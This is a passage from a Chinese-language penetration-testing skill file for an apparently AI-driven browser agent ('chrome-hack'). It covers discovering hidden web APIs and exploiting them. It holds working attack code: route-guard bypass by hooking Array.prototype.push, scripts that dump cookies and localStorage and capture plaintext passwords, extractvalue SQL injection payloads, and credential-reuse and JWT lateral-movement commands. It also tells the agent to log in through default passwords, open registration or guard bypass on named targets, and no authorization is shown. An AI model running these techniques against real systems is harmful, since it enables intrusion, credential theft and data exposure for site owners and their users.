  return {inlineLen: inline.length, hasBabel: inline.includes('text/babel') || inline.includes('createApp') || inline.includes('React'), apis: [...new Set(inline.match(/["'`](\/api\/[^"'`\s]{2,50})["'`]/g) || [])].slice(0,20)};
}
```

### Step 0.5: 登录面强制判定（2026-08-03 门禁, 不可跳过）

> **为什么是门禁**: 民航/宠物医院/本地生活AI 三目标, 昨日全停在"curl 读接口、记泄露"就划走;
> 次日深挖全部进后台出高危。根因不是工具, 是"能登录就登录"只是原则建议, 现场没强制门禁就被划走。
> **从今天起这步是流程内不可跳过的一步, 不是可选的建议。**

**每到一个 Web 目标, 先答三问:**

```
三问:  能注册?  有默认口令?  无登录墙?
任一为是 → 标记"🟢 必深挖", 立即进入登录/注册流程 → 进后台抓完整 API 面
三问全否 + 登录接口有验证码 → 标记"🔒 登录面受限", 走其他维度(未授权/openapi/静态)
```

**判定方法:**
1. 打开首页看登录页文案(民航: "默认密码CKG+工号, 临时管理账号771387" 一行字=默认口令白给)
2. 测注册接口开放 (注册不限验证码 = 必深挖目标)
3. 看有无登录墙 (宠物医院 SPA 直开即管理员后台 = 无登录墙)
4. 登录接口有验证码但注册不限 → 仍走注册拿 token 深挖

**三问命中后的动作(不可停在读):**
- 登录/注册 → 拿 token → **进后台遍历功能模块** → 抓登录后完整 API 面
- 后台 API 面 = 未登录面 10 倍(功能触发懒加载 chunk / 业务接口全暴露)
- **禁止停在 curl 读接口就记成果**——昨天本地生活AI 就是"注册拿了token 但只测报表/策略几个接口"就写"隔离良好", 今天枚举 douyin/* 白区接口直接打出真实订单越权

**负面结论须枚举支撑(门禁配套):**
```
"隔离良好 / 无越权 / 加认证" 这类负面结论, 必须:
  1. 拉全量 openapi/接口清单 (按价值分组枚举)
  2. 注册后实测越权 (douyin/subscription/ai 等"看起来不该碰"的接口更要试)
  3. 全量未授权 + 注册后越权 两个维度跑完, 才允许写负面结论
禁止: 抽查几个接口就写"隔离良好"(那是把推测写成事实)
```

### Step 1: 判断框架 + 提取运行时路由

**用 `chrome-hack.js` 的 ① 运行时Vue路由提取**（等价 Get_Vue_0.js 的 listAllRoutes，覆盖 Vue Router 2/3/4）：

**React 懒加载 chunk（API 常藏这里, 2026-08-02 练习补）**:
> 实测水滴家园: React Router 路由在 main.js 可提取, 但 **API 在懒加载 chunk 里, 未登录不加载 → 拿不到 API 面**。

```
React 后台 API 分布规律:
  1. main.js: 只有路由 + 少量通用 API
  2. 业务 API 在 chunk 里: chunk 是路由懒加载的, 访问该路由才加载
  3. 未登录 → 路由被守卫挡 → chunk 不加载 → API 不暴露
  4. 进后台(弱口令/注册/绕过) → 访问路由 → chunk 加载 → API 全集
```

**处理**: React 站路由提取后, 若 API 拿不全 → **优先尝试登录进后台**(弱口令/注册/守卫绕过), 登录后访问各路由加载 chunk 提 API。

**React Router 路由提取（React 站用这个, 2026-08-02 补）**:
```javascript
// React Router 路由在 __INITIAL_STATE__ / 路由配置里
async () => {
  const r = {framework:'React', routes:[]};
  // 从 __INITIAL_STATE__ (Next/SSR) 提路由
  if (window.__INITIAL_STATE__) {
    try { r.routes = JSON.stringify(window.__INITIAL_STATE__).match(/"(?:path|route|to)":"(\/[^"]+)"/g) || []; } catch(e){}
  }
  // 从 react-router 实例 (webpackJsonp 里的 history/location)
  if (window.__history__ || document.querySelector('#root')._reactRootContainer) {
    // React Router 4+ 路由在内存, 需 hook history
    try {
      const root = document.querySelector('#root');
      if (root._reactRootContainer?._internalRoot?.current) {
        const fiber = root._reactRootContainer._internalRoot.current;
        r.routes = fiber.memoizedState?.memoizedState || 'react fiber found';
      }
    } catch(e){}
  }
  return r;
}
```

**Webpack chunk 提取（Webpack 分包站, 2026-08-02 补）**:
```javascript
// webpackJsonp chunk map: 找到所有 chunk 的完整列表
async () => {
  const r = {framework:'Webpack', chunks:[]};
  // webpackJsonpCallback 注册的 chunk map
  if (window.webpackJsonp) {
    try {
      r.chunks = Object.keys(window.webpackJsonp).length;
    } catch(e){}
  }
  // 从主 bundle 找 chunk map: {"id": "./path/chunk.js"}
  const scripts = [...document.querySelectorAll('script[src]')].map(s=>s.src).filter(s=>!s.includes('node_modules'));
  for (const s of scripts.slice(0,3)) {
    try {
      const t = await (await fetch(s)).text();
      const chunks = t.match(/["']([a-zA-Z0-9_\-\.]+\.js)["']\s*:\s*function/g) || [];
      const jsonp = t.match(/["']([a-zA-Z0-9_\-\.]+\.js)["']\s*,\s*\d+\s*,\s*\{/g) || [];
      r.chunks += chunks.length + jsonp.length;
    } catch(e){}
  }
  return r;
}
```

```javascript
// 直接执行 chrome-hack.js 脚本① (复制其内容, 或参考 Get_Vue_0.js)
// 核心: 找 Vue 根实例 → $router → 提取所有路由
async () => {
  const result = { framework: null, routes: [], storages: {} };
  const safe = (obj) => { try { return JSON.parse(JSON.stringify(obj, (k,v) => typeof v === 'symbol' ? undefined : v)); } catch(e) { return String(obj).slice(0,200); } };
  function findVueRoot(root, maxDepth=500) {
    const q = [{node: root, depth: 0}];
    while (q.length) {
      const {node, depth} = q.shift();
      if (depth > maxDepth) break;
      if (node.__vue_app__ || node.__vue__ || node._vnode) return node;
      if (node.nodeType === 1 && node.childNodes) for (let i=0;i<node.childNodes.length;i++) q.push({node: node.childNodes[i], depth: depth+1});
    }
    return null;
  }
  function listAllRoutes(router) {
    const list = [];
    try {
      if (typeof router.getRoutes === 'function') { router.getRoutes().forEach(r => list.push({name:r.name,path:r.path,meta:r.meta})); return list; }
      if (router.options?.routes) {
        (function traverse(routes, base=''){
          routes.forEach(r => {
            const fp = (!r.path) ? (base||'/') : (r.path.startsWith('/') ? r.path : (!base||base==='/') ? '/'+r.path : base+'/'+r.path);
            list.push({name:r.name,path:fp,meta:r.meta});
            if (Array.isArray(r.children)&&r.children.length) traverse(r.children,fp);
          });
        })(router.options.routes);
        return list;
      }
      if (router.matcher?.getRoutes) { router.matcher.getRoutes().forEach(r => list.push({name:r.name,path:r.path})); return list; }
      if (router.history?.current?.matched) { router.history.current.matched.forEach(r => list.push({name:r.name,path:r.path})); return list; }
    } catch(e) {}
    return list;
  }
  const root = findVueRoot(document);
  const app = document.getElementById('app');
  if (root?.__vue_app__ || app?.__vue_app__) {
    result.framework='Vue3';
    const router = (root?.__vue_app__||app.__vue_app__).config?.globalProperties?.$router;
    if (router) result.routes = listAllRoutes(router);
  } else if (root?.__vue__) {
    result.framework='Vue2';
    if (root.__vue__.$router) result.routes = listAllRoutes(root.__vue__.$router);
  } else if (document.querySelector('#root')) result.framework='React';
  else result.framework='unknown';
  try { result.storages.localStorage = safe({...localStorage}); } catch(e){}
  try { result.storages.cookies = document.cookie; } catch(e){}
  return result;
}
```

**若 `evaluate_script` 提取不到路由**（DOM 时机问题），用 AntiDebug 的 `Get_Vue_0.js`（DOM 监控版，`@run-at document-start`）——它能等到 Vue 实例挂载后再抓，需要把它注入为 content script 或配合 navigate_page 的 initScript。

### Next.js/SSR 场景（2026-08-02 实战, 2 目标验证）

**特征识别**: `_next/static/`、`__NEXT_DATA__`(Pages Router)、`main-app` chunk(App Router)、`?_rsc=` 请求(RSC)。

**API 发现要点**:
```
1. App Router: __NEXT_DATA__ 无, 业务在 Server Actions + 独立 /api/ 路由
   → 测 /api/health /api/auth/login 等独立路由
   → chunk 里 API 少(在 RSC/Server Actions)
2. Pages Router: __NEXT_DATA__ 有 buildId → /_next/data/{buildId}/{path}.json 是数据接口
3. 登录接口字段名: 常非标准 {account,password} {name,role,password}
   → 从登录响应报错反推字段 ("缺少账号或密码")
4. 业务角色可能无密码: 隐患系统 {name,role,password:""} 业务角色直接登录
   → 认证缺陷: 角色分离但业务角色无验证
```

**实战验证**:
- 道闸广告: App Router + 登录锁定(5次423), /api/health 泄露服务名
- 隐患系统: **认证缺陷** {name,role,password:""} 隐患登记/整改角色无密码登录 → 完整业务操作

### Step 2: 遍历路由 → 访问 → 收集触发的 chunk + API

**用 `chrome-hack.js` 的 ② API捕获Hook + ⑤ 访问路由触发API**（等价 hook_fetch.js + hook_xhr_open.js）：

```
1. 先注入 API 捕获 Hook（fetch + XHR）到页面:
   evaluate_script 执行 chrome-hack.js 脚本② → 之后所有 fetch/XHR URL 存入 window.__hacked_apis__
2. 逐个访问路由:
   对 Step 1 的路由列表, navigate_page 或 脚本⑤(location.hash) 逐个访问
3. 读取捕获的 API:
   evaluate_script 执行脚本③ → 返回全部 window.__hacked_apis__
   或 list_network_requests(resourceTypes=["fetch","xhr"]) 双保险
4. 记录: 路由 + 触发的所有 API 请求
```

**关键**: 后台路由访问时组件 mounted 会自动请求业务 API，即使 401 也暴露了**真实接口清单**。

**懒加载 chunk 抓取**: 访问路由会触发加载对应 chunk，用 `performance.getEntriesByType('resource')` 抓新加载的 JS，再对 chunk 跑静态 API 提取（`desapi` / `vue_route_extract`）。

### Step 2.5: 双通道 API 提取（2026-08-02 落地，最完整）

> **单独用哪个都不完整，必须合并。** 实测本地生活AI: 手动提取30个(漏模板字符串), desurl提取更多(漏${}拼接), 合并≈95%全。

**通道 A — desurl_extract 提取字面量 API（规则化）**：
```bash
# 先抓 HTML/JS 到本地
python fetch_html.py http://target/static/index.html
# 用 desurl 10 策略提取 (覆盖 string_literal/raw_url/axios_fetch/router)
python AIENV\toolkit\desurl_extract.py uris local.html
```
覆盖: 纯字面量路径 `/api/shop/list`、`/api/login`、axios 调用、路由 path

**通道 B — 浏览器 evaluate_script 补模板字符串（动态拼接）**：
```javascript
// desurl 的 string_literal 正则匹配不到带 ${} 的模板字符串, 需浏览器手动补
async () => {
  const t = await (await fetch('/static/index.html')).text();
  // 模板字符串: /api/data/overview?shop_id=${id}
  const tmpl = [...new Set(t.match(/["'`](\/[a-zA-Z0-9_\/\-.]+(?:\?[^"'`]*)?\$\{[^"'`]*\}[^"'`]*)["'`]/g) || [])];
  // 动态拼接: /api/goods/${row.id}
  const dyn = [...new Set(t.match(/["'`](\/[a-zA-Z0-9_\/\-.]+)\/\$\{[^"'`]*\}["'`]/g) || [])];
  return {template: tmpl, dynamic: dyn};
}
```
覆盖: `/api/data/overview?shop_id=${id}`、`/api/goods/${row.id}?status=` 等 desurl 漏的

**合并去重 = 完整 API 面**:
```
通道A(desurl字面量) + 通道B(浏览器模板字符串) → 去重 → 完整业务API清单
```

**铁律**: 提取 API 必须**双通道都跑**, 先 desurl 再浏览器补模板字符串, 不单独用任何一个。

### Step 2.6: 假接口甄别（2026-08-02 实战）

> **前端 API ≠ 真实接口。** 实测嵘领数字 HTML 里有 `/api/exec`、`/api/docker` 看着高危, 实际后端全 404(前端写了但后端没实现)。

**提取到的 API 必须批量探测验证**:
```bash
# 用 parallel_probe 验证提取的 API 哪些真实存在
python AIENV\toolkit\parallel_probe.py --target "http://target" --paths "/api/a,/api/b,/api/c"
```

**判定**:
- 200 + 数据 = 真实接口 (可能未授权)
- 401/403 = 真实接口需认证
- 404/405 = 不存在或方法错 (换 POST 试)
- **404 "Cannot GET" / nginx 404 = 前端假接口, 剔除**

**规律**: 前端 HTML 里的 API 约 50-80% 真实存在, 其余是前端设想但后端未实现。必须实测区分, 不能信前端。

### Step 3: 绕过路由守卫（登录保护时）

若访问后台路由被弹回登录页，**用 `chrome-hack.js` 的 ④ 路由守卫绕过**（等价 Clear_vue_Navigation_Guards.js，hook `Array.prototype.push` 拦截守卫注册，用堆栈判断是否来自 beforeEach/beforeResolve）：

```javascript
// chrome-hack.js 脚本④ 核心
() => {
  if (window.__guard_cleared__) return 'already cleared';
  window.__guard_cleared__ = true;
  const origPush = Array.prototype.push;
  Array.prototype.push = function(...items) {
    const stack = new Error().stack || '';
    if (stack.includes('beforeEach') || stack.includes('beforeResolve')) {
      console.log('[chrome-hack] 已拦截路由守卫注册');
      return this.length; // 不 push → 绕过守卫
    }
    return origPush.apply(this, items);
  };
  return 'guard cleared';
}
```

**注入时机**: `navigate_page(initScript="<script④内容>")` 在新文档加载前注入 → 守卫注册时即被拦截。

**完整版守卫绕过**: 直接用 AntiDebug 的 `Clear_vue_Navigation_Guards.js`（处理更全，含 beforeResolve）。

**替代方案**: [[vue-frontend-bypass]] 的 Vite initScript XHR 拦截（Vue3）/ Nuxt 清守卫（Vue2）。

### Step 4: 提取业务 API + 去重

```javascript
async () => {
  // 从 performance 资源 + 已抓 XHR 提取 API
  const apis = new Set();
  performance.getEntriesByType('resource').forEach(r => {
    if (r.name.includes('/api/') || /\/v\d+\//.test(r.name)) apis.add(r.name);
  });
  return [...apis];
}
```

### Step 5: API 未授权探测（核心价值）

对发现的 API 集合，用 `parallel_probe.py` 批量测未授权：
```
python AIENV\toolkit\parallel_probe.py --target "http://target" --paths "/api/a,/api/b,/api/c"
```
- 200 且返回数据 → 未授权接口（高价值）
- 401 → 接口存在需认证（记录，等 token）
- 404 → 伪路径剔除

### Step 6: 参数提取 Fuzz + 真实 API SQLi 注入（深入利用）

**对存活/有数据的 API 端点，用 `param-fuzz.py` 提取有效参数 + 批量 SQLi 概率测试：**

```bash
# 单端点批量fuzz（推荐）— 一次带所有高SQLi概率参数 → 对比基线 → 差异二分定位
python param-fuzz.py https://target/api/user

# 批量扫描API列表（从 chrome-hack 发现的 API 集合）
python param-fuzz.py scan apis.txt

# 指定方法+请求体（POST 接口）
python param-fuzz.py https://target/api/login --method POST --json-body '{}'

# 行业参数词典（补全业务参数）
python param-fuzz.py https://target/api/user --dict C:/baidunetdiskdownload/0628/para/Web-参数Fuzz全字典.md
```

输出：`/api/user → [id, page, sort, status]`（确认有效参数）

**对确认有效的参数 → 用 [[biz-sqli-manual]] 手工 SQLi 验证（真实 API 注入）：**

```
Step 1 探测参数类型: 对比原始/加引号响应 → 引号报错 = 报错注入
  curl "https://target/api/user?id=1"      → 基线
  curl "https://target/api/user?id=1'"     → 报错? 注入点
  curl "https://target/api/user?id=1''"    → 恢复? SQL语法闭合
Step 2 确认注入类型:
  布尔盲注: AND 1=1 正常 ≠ AND 1=2 异常
  时间盲注: SLEEP(5) 响应>5s
  报错注入: extractvalue 返回 XPATH syntax error: '~数据~'
  UNION:   ORDER BY 10 报错 vs ORDER BY 5 正常 → 列数
Step 3 提数: 报错注入 extractvalue(1,concat(0x7e,(select database()),0x7e))
Step 4 WAF检测: 发现"请求已被拦截" → 换绕过（[[waf-bypass-techniques]]）
```

**关键铁律**: 参数 fuzz + SQLi 必须**对浏览器发现的真实 API** 执行——这是静态提取永远做不到的（只有运行时才知道参数名）。

### Step 7: 响应回显 → 反推可注入参数（2026-08-02 实战方法）

> 最强 API 漏洞挖掘手法之一：**响应体里的内部字段名，识别语义后反推为可注入参数**。
> 实战案例: 签到响应 data.userSign 回显 `signAnotherFlag:1` → 语义"再次签到标记" → 主动注入 → 绕过单签锁(1套餐4座位)。

**三步发现链**:
```
第1步 响应泄露参数名: 正常操作, 服务端响应 data 里回显内部字段
      (不是客户端传的, 是服务端自动写入的"状态开关")
第2步 语义反推: 从字段名推断功能 (sign+Another+Flag=再次签到标记)
      + 值吻合当前场景(值=1 正好是"第二签")
第3步 主动注入验证: 不带=报错(单签锁), 带该参数=绕过成功
```

**关键触发点**:
```javascript
// 每次 API 调用后, 检查响应里有没有"服务端回填的内部字段"
async () => {
  const r = await fetch('/api/xxx', {method:'POST', ...});
  const data = await r.json();
  // 找出响应中"我们没传但服务端返回"的字段
  return {responseKeys: Object.keys(data.data||{}), su<集团>ious: /Flag|Flag$|Allow|Enable|Skip|Bypass|Mark|Sign|is\d/.test(JSON.stringify(data))};
}
```

**重点观察对象**（服务端常回显的内部开关）:
```
*Flag / *Mark / *Allow / *Enable / *Skip / *Bypass / is* / can* / *Status
cross* (跨场景) / sign* (签到) / multi* (多开) / force* (强制)
```

**判断是否漏洞（不只是参数滥用）**:
```
✅ 是漏洞: 参数名来源=响应回显(信息泄露) + 后端把开关完全交客户端控制(缺归属/状态校验)
   → 影响: 绕过校验/资源耗尽/计费损耗/账户锁死
❌ 非漏洞: 参数本来客户端就该传的合法字段
```

**影响量化 + 测试纪律**:
```
1. 影响分析: 不算"能绕过", 要量化 → 占满门店座位=资源耗尽 / 多开扣费模型
2. 测试可逆: 测试后立即恢复(签退/释放), 不留污染
3. 证据链: 记录原始响应片段, 证明是"服务端回显"非猜测
4. 落库: 高危 + 完整复现路径(含响应回显证据)
```

### Step 8: desjs 结果复查（2026-08-02 用户铁律, 静态→动态闭环）

> **desjs fuzz 结果复查必须用 chrome-hack 浏览器验证。** desjs 只输出路径(静态), 真假/利用/数据面靠浏览器核实。

**流程闭环**:
```
desjs 产出 hits (D:\Backup\Downloads\desjs_auto\*_hits.txt)
  ↓
chrome-hack 打开目标 (Step 0-7)
  ↓
双通道验证: desjs 发现的路径 逐个浏览器打开确认
  → 200真接口? 未授权? 逻辑漏洞? 数据面?
  ↓
深挖: 对真实接口做未授权/越权/认证缺陷/响应回显
  ↓
新手法/新框架适配 → 同步更新 chrome-hack skill + desjs
```

**复查要点**:
```
1. desjs hits 里每个 200 接口 → 浏览器实际验证响应内容(是数据还是壳)
2. desjs 漏掉的 → 双通道提取补齐(desjs只静态, 浏览器看运行时)
3. 发现的新漏洞手法 → 更新 skill (如 Step 7 响应回显)
4. 发现的新框架特征 → 更新 desjs dict/extract (如 /association, ?_rsc=)
```

**分工**:
- **desjs** = 静态发现引擎 (自动 fuzz 找路径)
- **chrome-hack** = 动态验证引擎 (浏览器确认真假 + 深挖利用)
- 两者配合, 复查发现 → 更新 skill

**快速筛选工具（2026-08-02 落地）**:
```bash
# desjs hits 快速筛真假 (SPA泛解析假阳性自动剔除)
python AIENV\toolkit\desjs_filter.py --dir D:/Backup/Downloads/desjs_auto
# 凭据利用自动化 (密码复用 + JWT横向)
python AIENV\toolkit\cred_exploit.py --base URL --password xxx --logins "/api/login"
python AIENV\toolkit\cred_exploit.py --base URL --jwt token --paths "/api/users/2"
```
- desjs_filter: ✅真接口/❌SPA壳/🔒需认证 三分类, curl秒筛
- cred_exploit: 拿到凭据后自动横向, 补利用闭环

---

## 3. 业务 API 前缀探测模板（发现隐藏 API 根）

**自定义 baseURL 优先（2026-08-02 练习补）**:
> 实测机动车检验: API 前缀是 `/association` 不是 `/api`。若依/自定义框架常改前缀, **必须从 JS 找 baseURL**, 不能只试 /api。

```
baseURL 查找优先级:
  1. 前端 JS: baseURL:"/xxx"、VUE_APP_BASE_API、VITE_GLOB_API_URL
  2. 页面 HTML: const API='/xxx'
  3. 常见自定义: /association /gui /live-api /admin-api /prod-api /dev-api
  4. 探测对比: 试 /api/login vs /<prefix>/api/login → 哪个 200 是真前缀
```

**定位 baseURL 后, 所有 API 都要拼上前缀再测**。

很多系统 baseURL 拼接，先探测常见 API 根 + 从 JS 找 baseURL 定义：

```javascript
async () => {
  const out = {};
  const bases = ['/api', '/api/v1', '/api/v2', '/v1', '/admin/api', '/rest', '/service'];
  for (const b of bases) {
    try {
      const r = await fetch(b, {method:'GET'});
      out[b] = r.status + ':' + (await r.text()).slice(0,80);
    } catch(e) { out[b] = 'ERR'; }
  }
  return out;
}
```

**JS 找 baseURL**: 页面 JS 里搜索 `baseURL`、`axios.create`、`VITE_API`、`API_URL`：
```javascript
async () => {
  const apis = [];
  for (const s of document.querySelectorAll('script[src]')) {
    try {
      const t = await (await fetch(s.src)).text();
      const m = t.match(/baseURL\s*:\s*["']([^"']+)["']/) || t.match(/API_URL\s*=\s*["']([^"']+)["']/);
      if (m) apis.push({src: s.src.split('/').pop(), baseURL: m[1]});
    } catch(e) {}
  }
  return apis;
}
```

---

## 4. 已实战验证的用例（直接可复现）

### M7S 流媒体管理系统 (admin/123456 登录)
```
路由提取: 51个后台路由 (device/monitor/stream-push/cluster/proxy/pull/transform)
未授权API: /api/device/list /api/record/list /api/stream/list /api/transform/list → 200 code:0
方法: 登录后 performance 抓 JS 资源 → 下载主JS → vue_route_extract.py 提取路由 → parallel_probe 测 API 前缀
```

### <客户公司> AI 运维平台 (未登录)
```
路由提取: 19个路由 (pam/bastion/web-browser/file-manager 等管理路由)
未授权接口: POST /api/v1/web-browser/sessions 无认证创建容器 + RDP凭据泄露
方法: fetch-js 抓 JS → vue_route_extract.py → 手工测关键接口
```

### Open WebUI (注册开放)
```
发现: enable_signup=true + admin邮箱/ID泄露 + 知识库元数据
方法: 注册 → /api/config 看功能开关 → 模型列表 API
```

---

## 5. 操作规范

1. **能登录就登录**：注册/弱口令/绕过，进入后台 = API 面大 10 倍
2. **每访问一个路由**：`list_network_requests(resourceTypes=["fetch","xhr"])` 抓 API
3. **重放验证**：发现 API 后 curl/parallel_probe 确认未授权可达
4. **参数深入**：存活 API 必须过 `param-fuzz.py` 提取参数 + `biz-sqli-manual` SQLi 验证
5. **记录**: 路由 + API + 有效参数 + 注入状态到 findings
6. **配合工具**：`vue_route_extract.py --fuzz` 兜底静态提取失败的动态路由
7. **止损**：登录面判定用 `login_surface.py`，验证码/SSO 系统不浪费时间

---

## 6. 敏感信息发现（顺带）

浏览器执行 JS 时还能发现：
- **localStorage/sessionStorage** 里的 token、API key、配置
- **响应头** 泄露的 Server/版本/框架
- **错误响应** 泄露的堆栈/DB信息/路径
- **WebSocket** 连接地址（实时接口）

```javascript
async () => {
  return {
    localStorage: {...localStorage},
    sessionStorage: {...sessionStorage},
    cookies: document.cookie,
    ws: performance.getEntriesByType('resource').filter(r => r.name.startsWith('ws')).map(r => r.name)
  };
}
```

---

## 7. 加密登录破解（AntiDebug 扩展增强）

登录加密（密码 AES/RSA 加密后才提交）是业务 API 发现的拦路虎。用 AntiDebug_Breaker 的加密 hook 破解：

### 7.1 JSON 序列化 hook — 看加密前明文 + 加密后密文

用 `Hook_JSEncrypt.js` 或轻量版：hook `JSON.stringify`，登录时明文密码在此出现：

```javascript
// 注入后: 登录提交时打印 JSON.stringify 内容
() => {
  const orig = JSON.stringify;
  JSON.stringify = function(...args) {
    try {
      const s = String(args[0]);
      if (s.includes('password') || s.includes('passwd') || s.includes('pwd')) {
        console.log('[chrome-hack] JSON.stringify捕获:', s.slice(0,300));
      }
    } catch(e) {}
    return orig.apply(this, args);
  };
  return 'json hook ready';
}
```

### 7.2 CryptoJS / JSEncrypt hook — 捕获密钥

用完整版 `Hook_CryptoJS.js`（捕获 AES key/iv）和 `Hook_JSEncrypt.js`（捕获 RSA 公钥）：

```
目标: 拿到加密 key → 本地可构造同加密 → 登录 API 可直接调用(绕过前端)
```

### 7.3 Cookie hook — 绕过 token/cookie 校验

用 `Hook_cookie.js`（篡改 cookie 值，如 admin token）。

### 7.4 使用方式

AntiDebug_Breaker 是 Chrome 扩展，需在 Edge 加载（`edge://extensions/` 开发者模式加载 `D:\Backup\Documents\extension\AntiDebug_Breaker-3.0.8`）。加载后：
1. 打开目标站点
2. 在 popup 中启用对应的 hook（fetch/xhr/crypto/cookie）
3. 页面操作登录/功能 → 控制台/扩展面板看到捕获的 API 请求 + 加密密钥
4. MCP `list_console_messages` 读取捕获内容

---

## 8. 双轨方案: 浏览器侦察 + 脚本突击 (2026-08-23 GIGAB2B 二轮验证固化)

> **结论先行: 纯浏览器方案不能单独成军, 但它与脚本是互补双轨——浏览器=侦察兵(发现层), 脚本=突击队(验证层)。**
> "浏览器找面, 脚本打面" 是这套方案的正确名字, 不是"纯浏览器渗透"。
> 实战验证: GIGAB2B 二轮(2026-08-22/23) — 浏览器发现 b2btest 懒加载 20→134 chunk
> 挖出 customer/card 金融 API 面 + manage 4503 API + shop 89 API; 但所有漏洞确认
> (验证码回显链/OSS 上传/审核状态推进) 全靠脚本重放。

### 8.1 分工铁律 (谁干什么)

| 层 | 角色 | 干什么 | 不干什么 |
|---|---|---|---|
| 浏览器(侦察兵) | 发现层 | performance 提取全量 JS、登录态导航触发业务 chunk、Network 面板看真实调用链、页面表单读参数字段 | **不验证漏洞**(重放/批量/加密复现都太慢) |
| 脚本(突击队) | 验证层 | 重放请求、批量探测、AES/RSA/HMAC 复现、漏洞确认、IDOR/越权遍历 | **不重新发现 API 面**(浪费, 情报卡已挖好) |

**顺序**: 浏览器提取 JS+路由+调用链 → 产出「API 情报卡」(URL/参数/登录态/已排除项)
→ 脚本按情报卡重放验证 → 落库 pentrack。禁止脚本冷启动重新发现(省 50%+ 时间)。

### 8.2 浏览器不可替代的价值 (为什么必须用浏览器)

1. **懒加载 chunk 全覆盖**: `performance.getEntriesByType('resource')` 拿 100% JS;
   curl 读 HTML `script src` 只覆盖 ~20%(b2btest: 20→102→134 个)。
   **登录态页面触发业务 chunk** → 导航到 buyer_central 等业务页 → 二次提取
   (114 个新 chunk, 挖出 customer/card、checkout/cashier 金融 API 面)。
2. **登录态天然可用**: cookie/CSRF token 自动带, 登录后可见的 chunk 和 API 才看得到。
3. **真实调用链可见**: Network 面板显示实际请求与运行时拼接参数
   (`module_keys=single_funds` 这种静态分析猜不到), 还能确认接口真假。
4. **风控免疫**: 完整请求头(X-CSRF-TOKEN/X-Requested-With/Referer)+ 真实浏览器指纹,
   比裸脚本少触发 WAF 和风控。

### 8.3 浏览器三大死穴 (为什么不能只靠浏览器)

1. **慢、串行、人工**: 一次一个页面, 导航超时 10-30s; 批量探测效率远低于脚本并发。
2. **只能"看"不能"打"**: 看到请求≠验证漏洞; 验证码回显链/签名计算/store 提交
   全是脚本干的。浏览器负责发现, 脚本负责复现, 缺一不可。
3. **交互式表单自动化难**: 20+ 字段资料表单浏览器手填慢且易错; 逆向 JS 参数后
   脚本直接提交反而快且可重复。

### 8.4 登录态 session 导出复用 (浏览器↔脚本桥)

浏览器登录后, 把会话交给脚本复用, 避免两套认证逻辑:

```
① evaluate_script: return document.cookie + localStorage 全量(含 token/CSRF)
② 存 cookies.json → 脚本 opener 加载 + 自动补 X-CSRF-TOKEN/X-Requested-With
③ 注意: 浏览器 fetch 禁止设置 XFF(受保护头), 伪造头必须走脚本/Python
```

### 8.5 超时治理 (导航卡死防呆)

- 导航超时 ≤10-15s, 失败即重试/换页, **不干等** (目标不可达是常态, 快速失败)
- 批量页面用 `workflow_browse_init/browse_next` 批次推进(3 个一组), 每批后调 check 增量
- 长耗时(大 JS 下载/全量提取)一律后台 job, 主线程继续干别的

### 8.6 实战复盘 (GIGAB2B 二轮, 2026-08-23)

```
b2btest 审核提交链打通(101→201): 浏览器逆向 store 参数结构 → 脚本用 OSS URL 填表提交
manage 4503 API 全量提取: 浏览器拿 JS → 脚本 regex 提取(浏览器只负责"拿到文件")
shop 独立系统识别: 浏览器 Network 看到 /shopify-app/ 前缀 → 脚本批量未授权探测
www 超时: 浏览器和脚本都卡(目标侧网络), 换 IP/HTTP/源站多方式重试仍失败 → 如实收口
```

**教训**: 二轮战果分配 = 浏览器发现面(懒加载/金融API/manage/shop), 脚本确认漏洞(全 10 个)。
单靠任一边都会输; "发现层+验证层" 分层是正确姿势。

---

## 参考文档

本技能 `references/` 下的补充文档:

- [10s-timeout-global-rule.md](references/10s-timeout-global-rule.md) — 全局铁律：阻塞等待≤10s/异步不走同步/爆破2min上限/WAF拦截放手
- [agent-t1-fast-path-strategy.md](references/agent-t1-fast-path-strategy.md) — Agent执行策略v3 — 三档优先级T1/T2/T3，最快路径优先，命中Flag立即返回，保留T3发散兜底
- [browser-cli-feedback-loop.md](references/browser-cli-feedback-loop.md) — 浏览器-CLI 反馈循环铁律：AI自己调CLI拿结果 → 驱动浏览器操作，每3步查一次增量
- [cdppro-cdp-mcp-split.md](references/cdppro-cdp-mcp-split.md) — cdppro.py CDP直连工具 + CDP/MCP分工铁律(交互走MCP/采集并发走CDP/卡死兜底)
- [chrome-devtools-mcp-setup-tutorial.md](references/chrome-devtools-mcp-setup-tutorial.md) — Chrome DevTools MCP 完整安装与使用教程 — 让其他AI和环境也能复现这套浏览器控制方案
- [chrome-hack-mandatory-rule.md](references/chrome-hack-mandatory-rule.md) — 渗透测试必用 chrome-hack skill 铁律 — 浏览器侧业务API发现/参数fuzz/SQLi注入是每个有Web面的目标的必经环节
- [des-cli-reference.md](references/des-cli-reference.md) — des — Des_workflow 统一 CLI v1.0 命令速查与设计理念
- [desjs-analysis-methodology.md](references/desjs-analysis-methodology.md) — DesJsFinder 产出分析 → 攻击决策的完整方法论（响应分类/API命名/版本映射/变形策略/决策模板）
- [desjs-fuzz-optimization.md](references/desjs-fuzz-optimization.md) — desjs fuzz 新框架适配优化 — extract模板字符串/动态拼接/baseURL + dict新框架模板 + 自定义前缀组合 (2026-08-02)
- [desjs-harvest-guide-20260801.md](references/desjs-harvest-guide-20260801.md) — desjs收割优化+Chrome MCP手工主战场纪律（路径统一/渗透引导清单/mark动作校验/read_desjs修复）
- [exploitation-escalation-combo.md](references/exploitation-escalation-combo.md) — 深度利用组合拳铁律：6种可强制执行的利用升级手法(管理凭据挖掘/全方法测试/白区接口/资源双方向/附件鉴权/前端兜底)
- [logic-execution-separation.md](references/logic-execution-separation.md) — 逻辑与执行分离铁律 — 非平凡代码逻辑禁以内联字符串传给任何命令行解释器，逻辑必须寄宿独立脚本文件，命令行只负责启动
- [login-surface-mandatory-check.md](references/login-surface-mandatory-check.md) — 登录面强制判定检查点：注册开放/无登录墙/默认口令=必进后台，禁止停在"读取泄露"；负面结论须枚举支撑
- [multi-agent-pentest-architecture.md](references/multi-agent-pentest-architecture.md) — 渗透测试Agent架构 — B线产出通知各Agent并行工作
- [poc-lookup-two-dirs.md](references/poc-lookup-two-dirs.md) — POC 查找只看 2 个目录（AIENV\poc 下），旧 wpoc-nday-exploit skill 已删除
- [standard-pipeline-workflow.md](references/standard-pipeline-workflow.md) — A线→B线→收割→浏览→验证 标准管线流程，不得跳过或乱序
- [web-brute-force.md](references/web-brute-force.md) — 无验证码 Web 登录爆破通用方案（Yakit MCP + curl 并发）

## 配套脚本

本技能 `scripts/` 下的脚本:

- `scripts/captcha_echo_check.py` — -*- coding: utf-8 -*-
